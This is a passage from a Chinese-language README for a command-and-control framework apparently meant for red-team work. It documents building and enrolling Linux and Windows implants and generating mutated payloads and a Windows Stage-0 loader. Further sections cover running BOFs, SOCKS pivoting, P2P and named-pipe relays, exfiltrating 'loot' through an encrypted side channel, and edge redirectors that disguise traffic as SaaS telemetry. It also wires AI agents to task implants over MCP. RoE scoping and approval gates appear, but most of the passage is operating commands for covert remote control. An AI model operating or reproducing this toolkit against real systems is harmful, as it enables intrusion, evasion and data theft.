internal/capability/    M1/M4 能力注册表、清单解析与三条硬门禁
internal/provision/     植入体配置格式（c2ctl 写、植入体读）
internal/buildfactory/  M5 BuildSpec、变异装配、静态预检、沙箱验证与血缘
internal/sandbox/       unshare/prlimit 受限进程执行与诊断
internal/analyzer/      M5 离线解析路由、解析器、worker 协调与幂等状态
internal/report/        M5 Markdown/JSON 评估报告渲染
internal/redact/        M6 可逆语义脱敏映射、Schema 还原与随机边界污点围栏
internal/roles/         M6 五类 AI Agent 角色常量与解析
internal/board/         M6 确定性世界模型投影与不可信文本拆分
internal/mcp/           M6 原生 MCP 服务（stdio/HTTP+SSE、工具/资源/通知/票据）
internal/ai/            M6 编排运行时（检查点、调度、意图编译、模型路由、轨迹）
internal/harden/        进程硬化（Linux RLIMIT_CORE=0）
internal/runbook/       M7 五级失陷处置 Runbook 定义
cmd/{teamserver,c2ctl,agentd,builder,analyzer,analyzer-worker}
                        Teamserver / CLI / AI 运行时与 MCP / 构建工厂 / 解析协调器与 worker
implant/workhorse/      Linux Workhorse 与 Windows/Ghost Go 构建档（含命名管道/中继）
implant/ghost/stage0/   原生 C Windows Ghost Stage-0 实验加载器
implant/abi/            插件 ABI 契约说明
edge/gateway/           无状态边缘前置二进制（L1 准入/诱饵/mTLS 回源）
profiles/               结构化 L1 塑形 Profile 示例
scripts/wine-local.sh   本地用户态 Wine 启动器（Wine 不随仓库分发）
scripts/build-ghost-stage0.sh  mingw-w64 构建原生 Ghost Stage-0 加载器
scripts/supply-chain-check.sh  依赖锁哈希/零出网/密钥卫生校验
deps.lock               go.mod / go.sum 的 SHA-256 依赖锁清单
tests/e2e/              端到端测试（Linux/Windows/M3/M4/M5/M6/M7）
web/                    TypeScript 契约生成物、嵌入式治理台与前端工程
policies/               示例策略包（YAML，CEL 表达式）
capabilities/           示例能力清单（YAML）
buildspecs/             示例 M5 构建配方（YAML）
models/                 示例 M6 分层模型路由配置（YAML）
lab/ agent/             后续/可选组件占位
Docs/                   设计文档与实施计划
adr/                    架构决策记录
```

## 开发命令

依赖：Go 1.26+、buf 1.76+、Node 24+。

```bash
make proto       # buf generate（Go + TS）
make lint        # buf lint
make test        # go test ./...
make build       # go build ./...
make typecheck   # web 下 tsc --noEmit
make check       # lint + test + build + typecheck
make e2e         # 真实二进制端到端测试（Linux/Windows/M3/M4/M5/M6/M7）
```

首次使用前安装生成器：

```bash
go install github.com/bufbuild/buf/cmd/buf@v1.76.0
go install google.golang.org/protobuf/cmd/protoc-gen-go@v1.36.12
```

`make breaking` 针对 Git 基线分支（默认 `main`）检查 Proto 兼容性。

## M1 手动验收

```bash
go build -o bin/teamserver ./cmd/teamserver
go build -o bin/c2ctl ./cmd/c2ctl
go build -o bin/workhorse ./implant/workhorse

./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# scope 必须覆盖 CheckinReport 里的全部 IPv4 地址（多网卡主机重复传 --scope）
./bin/c2ctl listener create --name lab --url http://127.0.0.1:8080 \
  --vrf vrf-lab --scope 127.0.0.0/8
./bin/c2ctl implant enroll --listener <listener_id> --out implant.json
./bin/workhorse -config implant.json &

./bin/c2ctl sessions ls
./bin/c2ctl run <session_id> linux.whoami --wait
./bin/c2ctl run <session_id> linux.cat --param path=/etc/hostname --wait
./bin/c2ctl trace <trace_id>
./bin/c2ctl events --follow
```

自动化版本见 `tests/e2e`；端到端测试在临时目录中启动 Teamserver、植入体和
`c2ctl`，不需要预先占用端口或写入 `~/.config`。

## M2 快速验证

```bash
# 在 M1 手动步骤的 listener/session 就绪后：
./bin/c2ctl build --listener <listener_id> --out payload.bin --source .
./payload.bin &                       # 内嵌配置，无需 -config

./bin/c2ctl socks --session <session_id> --listen 127.0.0.1:1080

./bin/c2ctl run <session_id> linux.upload \
  --param path=/tmp/demo.txt --param data_base64=aGVsbG8= --wait
./bin/c2ctl cleanup plan
./bin/c2ctl cleanup run --session <session_id>

./bin/c2ctl download <session_id> /path/to/large-file --out local.bin --chunk-size 65536
./bin/c2ctl upload <session_id> ./local.bin /tmp/remote.bin --chunk-size 65536

# P2P：原始 TCP 转发到 listener，或 L3 RELAY 隔离中继（子载荷直接连父节点）
./bin/c2ctl run <session_id> linux.p2p_listen \
  --param listen=127.0.0.1:18080 --param target=127.0.0.1:8080 --wait
./bin/c2ctl build --listener <listener_id> --out child.bin --source . \
  --server-url http://127.0.0.1:18080
./bin/c2ctl run <session_id> linux.p2p_listen \
  --param listen=127.0.0.1:18081 --param transport=relay --wait
./bin/c2ctl build --listener <listener_id> --out relay-child.bin --source . \
  --server-url http://127.0.0.1:18081
# Windows 会话：SMB Named Pipe 父/子（child 用 --server-url pipe://cs-demo）
./bin/c2ctl run <session_id> linux.p2p_listen \
  --param 'listen=\\.\pipe\cs-demo' --param transport=smb --wait

# OOB 加密分片旁路（Hub 仅见密文，get 后远端 burn）
./bin/c2ctl oob serve --listen 127.0.0.1:9000 --admin-token change-me &
./bin/c2ctl oob offer --hub http://127.0.0.1:9000 --admin-token change-me \
  --chunk-count 4 --base-url http://127.0.0.1:9000 --out offer.json --key-out offer.key
./bin/c2ctl oob put --offer offer.json --key offer.key --file ./loot.bin
./bin/c2ctl oob get --offer offer.json --key offer.key --out ./restored.bin

./bin/c2ctl run <session_id> linux.bof \
  --param path=internal/coffload/testdata/bof_demo.o --wait
./bin/c2ctl bof <session_id> tests/e2e/testdata/bof_beacon_demo.o \
  --arg z:world --arg i:42          # Windows 会话：Beacon API + KERNEL32$ 导入
./bin/c2ctl implant revoke <implant_uuid>
```

`python3` 或自带的 SOCKS5 客户端可通过 `socks` 监听访问目标可达网络。
端到端自动化见 `tests/e2e`（`make e2e`）。

## M3 边缘前置与信封加密快速验证

```bash
go build -o bin/teamserver ./cmd/teamserver
go build -o bin/c2ctl ./cmd/c2ctl
go build -o bin/edge ./edge/gateway

# 1. 口令文件启用信封加密（Argon2id → KEK → db/blob/vault DEK）
head -c 32 /dev/urandom | base64 > ./passphrase && chmod 600 ./passphrase
./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken \
  --passphrase-file ./passphrase --edge-addr 127.0.0.1:7444 &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# 2. 建 Listener（自动生成 per-listener L1 边缘密钥）并发布塑形 Profile
./bin/c2ctl listener create --name edge-lab --url http://127.0.0.1:8080 \
  --vrf vrf-edge --scope 127.0.0.0/8
./bin/c2ctl profile publish --listener <listener_id> --id saas-telemetry \
  --version 1 --file profiles/example-saas-telemetry.json

# 3. 注册并启动两个边缘节点（mTLS 回源自动建立并拉取 Profile）
./bin/c2ctl edge create --name edge-a --listen 127.0.0.1:9443 --out edge-a.json
./bin/edge --config edge-a.json &
./bin/c2ctl edge create --name edge-b --listen 127.0.0.1:9444 --out edge-b.json
./bin/edge --config edge-b.json &

# 4. 构建经主/备边缘上线的载荷（L1 只看到 L2 密文）
./bin/c2ctl build --listener <listener_id> --out edge-payload --source . \
  --edge-url https://127.0.0.1:9443 --edge-url https://127.0.0.1:9444
./edge-payload &
./bin/c2ctl sessions ls
./bin/c2ctl run <session_id> linux.whoami --wait

# 5. 热发布 v2（v1 保持共存）、计划迁移、吊销、PKI 与密钥焚毁
./bin/c2ctl profile publish --listener <listener_id> --id saas-telemetry \
  --version 2 --file profiles/example-saas-telemetry.json
./bin/c2ctl listener endpoints <listener_id> \
  --url https://127.0.0.1:9444 --url https://127.0.0.1:9443
./bin/c2ctl edge list
./bin/c2ctl edge revoke <edge_id>
./bin/c2ctl pki issue-role --role ai --name recon --out-prefix ./ai-recon
./bin/c2ctl pki cold-root --out operator-signing-key.pem --pub-out operator-signing-pub.pem
# teamserver 启动时加 --shred-pubkey ./operator-signing-pub.pem
./bin/c2ctl key shred --confirm --confirm-phrase SHRED-ENVELOPE \
  --hardware-key operator-signing-key.pem  # 不可逆：双确认 + 硬件密钥断言
```

### 控制面 mTLS 登录

先用保留的 token 管理端口签发短效操作员证书，再用独立的凭据文件走 mTLS：

```bash
./bin/c2ctl pki issue-role --role operator --name alice --out-prefix ./alice
export CYBERSTRIKE_CREDENTIALS=./creds-alice.json
./bin/c2ctl login --server 127.0.0.1:7445 \
  --cert ./alice.crt --key ./alice.key --ca ./alice-ca.crt --name alice
./bin/c2ctl listener list
./bin/c2ctl pki issue-role --role builder --name factory --out-prefix ./factory
./bin/c2ctl pki revoke <serial>      # 下一次 RPC 立即 PermissionDenied，活动流同步取消
unset CYBERSTRIKE_CREDENTIALS
```

角色权限：`operator` 可调用全部 `ControlService`；`ai` 可读会话/事件/能力并
`CreateTask`，但不能创建 Listener/修改边缘或 Profile/吊销或焚毁；`builder`
仅允许构建相关的最小 RPC（`GetServerInfo`/`ListListeners`/`EnrollImplant`/
`GetEdgeBundle`/`RecordPayload`/`ListPayloads`/`Keepalive`）；`analyzer` 仅允许
`GetServerInfo`/`GetArtifact`/`ListEvents`/`WatchEvents`/`ApplyGraphDiff`/
`Keepalive`。`--admin-mtls-addr -` 可关闭 mTLS 监听，
`--admin-mtls-host <dns>`（可重复）追加服务端证书 SAN。完成首轮证书签发后，
可用 `--admin-addr -` 重启 Teamserver 进入严格 mTLS 模式：legacy token gRPC
不再监听，token 鉴权与 Web `Login` 全部拒绝（`--admin-addr` 与
`--admin-mtls-addr` 不能同时为 `-`）。

边缘 `ListenAddr` 是纯 `host:port`，载荷的 `--edge-url` 使用 `https://`（边缘
节点默认生成内存内一次性自签外层证书；植入体不固定外层证书，真实认证由
L2 Noise_IK 完成，以兼容企业 SSL 审查代理）。WebSocket 载体使用同一结构化
Profile，令牌放在 Query 中（`gate.token_in=query`），边默认监听 HTTP/1.1 与
HTTP/2（ALPN `h2`）。`--deadman-timeout 30m` 启用可逆冷锁；`key shred` 需要
`--confirm`、`--confirm-phrase SHRED-ENVELOPE`、离线 `--hardware-key` 断言，且
Teamserver 启动时通过 `--shred-pubkey` 固定公钥。

端到端自动化见 `tests/e2e`（`make e2e` / `go test ./tests/e2e -run M3 -v`）。

## M4 治理闭环快速验证

```bash
go build -o bin/teamserver ./cmd/teamserver
go build -o bin/c2ctl ./cmd/c2ctl
./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken \
  --policy-file ./policies/example-policy.yaml \
  --reconcile-interval 1s --session-offline-grace 5s --session-lost-grace 10m &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# 能力清单 lint / 发布（三条硬门禁）
./bin/c2ctl capability lint --file capabilities/example-manifest.yaml
./bin/c2ctl capability publish --file capabilities/example-manifest.yaml
./bin/c2ctl capabilities

# 策略查看与干跑
./bin/c2ctl policy list
./bin/c2ctl policy simulate --session <session_id> --capability linux.upload \
  --param path=/tmp/demo --param data_base64=aGk=
./bin/c2ctl policy simulate --session <session_id> --capability linux.upload \
  --param path=/tmp/demo --param data_base64=aGk= --force
./bin/c2ctl policy apply --file ./policies/example-policy.yaml   # 先回归校验再热加载

# 高噪动作 -> HITL 审批；或签发战术包络
./bin/c2ctl run <session_id> linux.upload \
  --param path=/tmp/demo --param data_base64=aGk=
./bin/c2ctl approvals list
./bin/c2ctl approvals approve <task_id> --reason reviewed
./bin/c2ctl envelope create --vrf vrf-lab --capability linux.upload \
  --max-noise 3 --risk-budget 100 --ttl 30m --reason wave-1
./bin/c2ctl run <session_id> linux.upload \
  --param path=/tmp/demo2 --param data_base64=aGk= --envelope <envelope_id> --wait

# 租约/栅栏、取消、清理与图谱
./bin/c2ctl lease acquire <session_id> --mode exclusive --ttl 10m
./bin/c2ctl run <session_id> linux.whoami --fencing-token <token> --wait
./bin/c2ctl lease release <session_id> --token <token>
# 共享读租约：不同操作员/Agent 分别 acquire shared，各自拿独立 token
./bin/c2ctl lease acquire <session_id> --mode shared --ttl 10m
./bin/c2ctl lease list                    # HOLDERS 列列出全部共享持有者
./bin/c2ctl run <session_id> linux.whoami --fencing-token <shared_token> --wait
./bin/c2ctl lease renew <session_id> --token <shared_token> --ttl 10m
./bin/c2ctl lease release <session_id> --token <shared_token>
./bin/c2ctl task cancel <task_id> --reason withdraw
./bin/c2ctl cleanup plan
./bin/c2ctl cleanup run --force
./bin/c2ctl graph --vrf vrf-lab

# 冷端 Ed25519 验签能力清单（teamserver 启动时加 --capability-pubkey <pub.pem>）
./bin/c2ctl pki cold-root --out ./cold_root.pem --pub-out ./cold_root.pub
./bin/c2ctl capability sign --file capabilities/example-manifest.yaml --key ./cold_root.pem
./bin/c2ctl capability publish --file capabilities/example-manifest.yaml \
  --signature-file capabilities/example-manifest.yaml.sig

# P2P 父子会话仅在同一 L3 RELAY/中继链路下建立；PARENT 列显示父会话
./bin/c2ctl sessions ls
./bin/c2ctl sessions cancel-tasks <parent_session> --cascade --reason stop

# 后台默认 15s 扫描；`sessions ls` 出现 SUSPENDED_OFFLINE 时任务不派发，
# 超过 lost grace 后可看 `events` 中 session.lost / lease.reclaimed，并用
# `c2ctl diagnose --session <session_id>` 查看 transport.session_lost 图层。
./bin/c2ctl events --limit 500
./bin/c2ctl diagnose --session <session_id>
```

浏览器打开 `http://127.0.0.1:7446/ui/`，输入 operator token 即可使用操作工作台；
页面通过 `/cyberstrike.v1.ControlService/<Method>` 与 `/api/web/build*` 调用
同一套鉴权接口。纯浏览器上线流程：左侧“载荷”→ 创建监听器（RoE CIDR 必须覆盖
目标上线 IP；URL 的 `host:port` 会立即被绑定，端口被占用会创建失败）→
生成载荷并下载 → 在目标运行下载的载荷 → 工作台会话树出现会话
→ 选中后在 C2 控制台执行 `whoami`、`ls` 等；右侧切到“文件”抽屉可输入目标路径
浏览目录、下载/上传/删除文件（文件分块通过任务引擎执行，上传/删除会要求人工
确认 `--force`）。Web 载荷构建需要在启动 Teamserver 时
让 `--web-build-source` 指向 CyberStrike 源码根目录（默认 `.`）并确保 `go`
可用；目录无效时“载荷锻造工厂”会显示禁用原因，监听器与配置管理仍可使用。
默认 `127.0.0.1` 仅适合本机验证；跨主机上线请填写 Teamserver 可达的 IP/域名并放行
对应端口；`https://` 与 `pipe://` 监听器不由本机动态端口逻辑绑定（分别交给边缘/TLS
终止与命名管道承载）。
页面顶部可随时切换明亮/黑暗主题，选择保存在浏览器本地。`--web-addr -` 可关闭 Web 监听，`--web-addr
127.0.0.1:0` 可用于端口探测/测试。高噪能力（noise_tier >= 3）由人类显式
`--force` 或有效包络覆盖；RoE 越界与 `--force` 无关，永远返回 HARD_DENY。

端到端自动化：`go test ./tests/e2e -run M4 -v`。

## M5 构建验证工厂与离线解析快速验证

```bash
go build -o bin/teamserver ./cmd/teamserver
go build -o bin/c2ctl ./cmd/c2ctl
go build -o bin/builder ./cmd/builder
go build -o bin/analyzer ./cmd/analyzer
go build -o bin/analyzer-worker ./cmd/analyzer-worker

./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken \
  --admin-addr 127.0.0.1:7443 --admin-mtls-addr 127.0.0.1:7445 \
  --implant-addr 127.0.0.1:7444 --web-addr 127.0.0.1:7446 &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# 工厂与解析器只拿最小权限 mTLS 证书
./bin/c2ctl pki issue-role --role builder --name factory --ttl 1h --out-prefix ./factory
./bin/c2ctl pki issue-role --role analyzer --name parser --ttl 1h --out-prefix ./parser

# 复制并修改 buildspecs/example-build.yaml 的 listener_id 后构建
./bin/builder --server 127.0.0.1:7445 \
  --cert ./factory.crt --key ./factory.key --ca ./factory-ca.crt \
  --spec ./buildspecs/example-build.yaml --out ./payload.bin --go go
./bin/c2ctl payloads

# 轮询 ArtifactCreated 并解析已入库产物（--once 处理完当前事件后退出）
./bin/analyzer --server 127.0.0.1:7445 \
  --cert ./parser.crt --key ./parser.key --ca ./parser-ca.crt \
  --data-dir ./var/analyzer --worker ./bin/analyzer-worker \
  --parser-version m5.0 --once
./bin/c2ctl events --limit 500
./bin/c2ctl graph --vrf vrf-lab

# 清理按倒序执行并追加 linux.stat 二次核销；导出报告
./bin/c2ctl cleanup run --force
./bin/c2ctl report --vrf vrf-lab --format md --out ./report.md
```

`mutation.level` 0–3 控制变异档位，`mutation.seed` 固定后同配方产物字节可复现；
不同 seed 的 sha256 与 `mutation_summary` 不同。`lab_fault: crash` 只用于演练
沙箱诊断闭环，正常构建不要填写。Analyzer 对 ZIP/Minidump 等不可信输入强制
运行在无网络、受限 CPU/文件大小/句柄/core=0 的沙箱 worker 中；解析失败与
恶意样本只记录失败诊断，不触发 Graph Diff。`c2ctl report` 的秘密只以指纹形式
出现，不包含明文。

端到端自动化：`go test ./tests/e2e -run M5 -v`。

## M6 AI 编排运行时与 MCP 快速验证

```bash
go build -o bin/agentd ./cmd/agentd

# 签发短效 AI 角色证书（agentd 强制校验 role=ai）
./bin/c2ctl pki issue-role --role ai --name recon-agent --ttl 12h --out-prefix ./ai-recon

# 方式一：MCP over stdio（面向外部 Agent 宿主）
./bin/agentd --server 127.0.0.1:7445 \
  --cert ./ai-recon.crt --key ./ai-recon.key --ca ./ai-recon-ca.crt \
  --data-dir ./var/agentd-mcp --role executor --mcp-stdio

# 方式二：MCP over HTTP + SSE（POST /mcp + GET SSE 通知流）
./bin/agentd --server 127.0.0.1:7445 \
  --cert ./ai-recon.crt --key ./ai-recon.key --ca ./ai-recon-ca.crt \
  --data-dir ./var/agentd-mcp --role recon --mcp-listen 127.0.0.1:7448

# 方式三：agentd 独立编排循环（OpenAI 兼容模型端点配置）
cp models/example-models.yaml ./my-models.yaml   # 修改 endpoint / api_key_env
./bin/agentd --server 127.0.0.1:7445 \
  --cert ./ai-recon.crt --key ./ai-recon.key --ca ./ai-recon-ca.crt \
  --data-dir ./var/agentd-run --role executor --agent-id recon-agent \
  --goal "enumerate the session identity with lowest noise" --vrf vrf-lab \
  --model-config ./my-models.yaml --max-steps 20 --max-tokens 50000 --resume
```

MCP 工具按角色最小权限过滤，能力工具由 Teamserver 能力契约动态生成（仅
`ai_allowed: true`）；`tools/call` 只返回异步 `TaskTicket`，等待通过
`wait_for_events` 与检查点停车实现，不阻塞大模型。所有合成标识符
（`H_*`/`U_*`/`SREF_*`/`SESS_*`/`dom*.local`/`198.18.*`）在入站还原时校验，
臆造词元直接返回 `E_UNMAPPED_REDACTION_TOKEN`；目标侧自由文本永远位于随机
边界的 `[[UNTRUSTED_TARGET_DATA_<随机>]]` 污点块中。`--redaction-mode
STRICT_LOCAL` 或 `offline_analyst` 角色只会路由到 `local: true` 的模型端点。
步数/Tokens/费用/无进展循环触发自动挂起并落盘检查点，`--resume` 后继续。
`agentd` 完全可选：不启动它时 M0–M5 全人工流程与测试不受影响。

端到端自动化：`go test ./tests/e2e -run M6 -v`。

## M7 硬化与实战前验收快速验证

```bash
go build -o bin/teamserver ./cmd/teamserver
go build -o bin/c2ctl ./cmd/c2ctl
./bin/c2ctl pki cold-root --out operator-signing-key.pem --pub-out operator-signing-pub.pem
./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken \
  --passphrase-file ./passphrase.sec --shred-pubkey ./operator-signing-pub.pem &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# 单张诊断视图（TraceID / task / session）
./bin/c2ctl diagnose --trace <trace_id>
./bin/c2ctl diagnose --task <task_id> --format json
./bin/c2ctl diagnose --session <session_id>

# 五级失陷 Runbook
./bin/c2ctl incident list
./bin/c2ctl incident show teamserver
./bin/c2ctl incident run implant --implant <implant_uuid>
./bin/c2ctl incident run edge --edge <edge_id>
./bin/c2ctl incident run ai --serial <ai_cert_serial> --agent <agent_actor_id>
./bin/c2ctl incident run operator --serial <operator_cert_serial>
# 默认可逆冷锁：保留 key_envelope.sealed，重启输入口令恢复
./bin/c2ctl incident run teamserver --mode freeze
# 仅明确决定永久放弃时：双确认 + 硬件密钥断言，不可逆密码学焚毁
./bin/c2ctl incident run teamserver --mode shred \
  --confirm --confirm-phrase SHRED-ENVELOPE --hardware-key ./operator-signing-key.pem

# 供应链、零出网与密钥卫生回归
./scripts/supply-chain-check.sh
```

完整处置步骤见 `Docs/M7失陷处置Runbook.md`，启用前逐项核对见
`Docs/M7授权项目启用检查单.md`。`FreezeServer`/`GetDiagnostics`/`ShredEnvelope`
均只对 operator 角色开放，AI/MCP 工具集永不暴露。

端到端自动化：`go test ./tests/e2e -run M7 -v`。

## 本地 Wine 运行环境

当前机器没有 root 免密权限，Wine 以用户态方式从 Kali 源提取安装：

```bash
# 已存在的本地目录（不随仓库分发）
#   ~/.local/share/cyberstrike/wine-root    # libwine/wine64/wine-common 等
#   ~/.local/share/cyberstrike/wineprefix2  # WINEPREFIX
./scripts/wine-local.sh /tmp/winhello.exe   # 运行 mingw 编译的 Windows PE
```

脚本默认使用上述路径，可用 `CYBERSTRIKE_WINE_ROOT` 覆盖。仓库里没有 Windows 二进制；
需要时用 `x86_64-w64-mingw32-gcc` 现场编译即可：

```bash
# 构建 Windows Ghost 档载荷并登记血缘
./bin/c2ctl build --listener <listener_id> --out ghost.exe --source . \
  --goos windows --goarch amd64 --ghost
./scripts/wine-local.sh ./ghost.exe &

# 重新编译 Beacon API 测试 BOF（如修改了夹具）
x86_64-w64-mingw32-gcc -c -O2 -fno-stack-protector \
  -fno-asynchronous-unwind-tables -fno-ident -mno-stack-arg-probe \
  -o tests/e2e/testdata/bof_beacon_demo.o \
  tests/e2e/testdata/bof_beacon_demo.c

# Windows Wine 端到端（未安装本地 Wine 时测试自动 skip）
go test ./tests/e2e -run TestWindowsGhostBOF -v

# 原生 C Ghost Stage-0 加载器构建与 Wine 验证
./scripts/build-ghost-stage0.sh /tmp/stage0.exe
go test ./tests/e2e -run 'TestM2WindowsNamedPipeP2P|TestM2GhostStage0NativeLoader' -v
```

`linux/amd64` 的 `linux.bof` 不依赖 Wine。
